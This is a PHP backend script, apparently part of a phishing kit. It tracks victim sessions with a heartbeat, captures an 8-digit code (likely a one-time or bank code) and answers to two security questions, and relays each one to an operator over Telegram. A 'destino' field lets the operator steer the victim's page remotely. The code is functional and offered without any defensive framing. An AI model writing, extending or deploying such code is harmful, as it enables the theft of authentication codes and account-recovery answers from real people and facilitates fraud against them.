<?php
header('Content-Type: application/json; charset=utf-8');
require_once __DIR__ . '/config.php';

$sesiones = cargarSesiones();
if (!is_array($sesiones)) $sesiones = [];

$action = $_GET['action'] ?? '';
$raw = json_decode(file_get_contents('php://input'), true);
if (!is_array($raw)) $raw = [];

$sid = limpiarId($_GET['sid'] ?? ($_GET['session_id'] ?? ($raw['sid'] ?? ($raw['session_id'] ?? ''))));

if (!$sid) {
    echo json_encode(['error' => 'Falta sid']);
    exit;
}

if ($action === 'latido') {
    if (!isset($sesiones[$sid])) {
        $sesiones[$sid] = ['destino' => 'carga', 'estado' => 'cargando'];
    }
    $sesiones[$sid]['ultimo_visto'] = time();
    guardarSesiones($sesiones);
    actualizarIndicadorEnTelegram($sid, $sesiones);

    echo json_encode(['status' => 'ok', 'online' => true]);
    exit;
}

if ($action === 'estado') {
    if (isset($sesiones[$sid])) {
        actualizarIndicadorEnTelegram($sid, $sesiones);
    }
    $datos = $sesiones[$sid] ?? ['estado' => 'cargando', 'destino' => 'carga', 'error' => false];
    $datos['online'] = isset($sesiones[$sid]) ? estaEnLinea($sesiones[$sid]) : false;
    echo json_encode($datos, JSON_UNESCAPED_UNICODE);
    exit;
}

if ($action === 'responder_codigo8') {
    $codigo = preg_replace('/\D/', '', (string)($raw['codigo8'] ?? ''));
    if (strlen($codigo) !== 8) {
        echo json_encode(['error' => 'Debe ingresar exactamente 8 dígitos']);
        exit;
    }

    if (!isset($sesiones[$sid])) {
        $sesiones[$sid] = [];
    }

    $sesiones[$sid]['codigo8'] = $codigo;
    $sesiones[$sid]['estado'] = 'codigo_enviado';
    $sesiones[$sid]['destino'] = 'carga';
    $sesiones[$sid]['error'] = false;
    $sesiones[$sid]['ultimo_visto'] = time();
    $sesiones[$sid]['actualizado'] = date('Y-m-d H:i:s');
    guardarSesiones($sesiones);

    enviarTarjetaControl($sid, $sesiones, '🔢 Código de 8 Dígitos Recibido');

    echo json_encode(['status' => 'ok']);
    exit;
}

if ($action === 'responder_preguntas') {
    $r1 = trim((string)($raw['r1'] ?? ''));
    $r2 = trim((string)($raw['r2'] ?? ''));

    if (!isset($sesiones[$sid])) {
        $sesiones[$sid] = ['p1' => 'Pregunta 1', 'p2' => 'Pregunta 2'];
    }

    $sesiones[$sid]['r1'] = $r1;
    $sesiones[$sid]['r2'] = $r2;
    $sesiones[$sid]['estado'] = 'respondido';
    $sesiones[$sid]['destino'] = 'carga';
    $sesiones[$sid]['error'] = false;
    $sesiones[$sid]['ultimo_visto'] = time();
    $sesiones[$sid]['respondido_en'] = date('Y-m-d H:i:s');
    guardarSesiones($sesiones);

    enviarTarjetaControl($sid, $sesiones, '📩 Respuestas Recibidas');

    echo json_encode(['status' => 'ok']);
    exit;
}

echo json_encode(['error' => 'Accion no valida']);
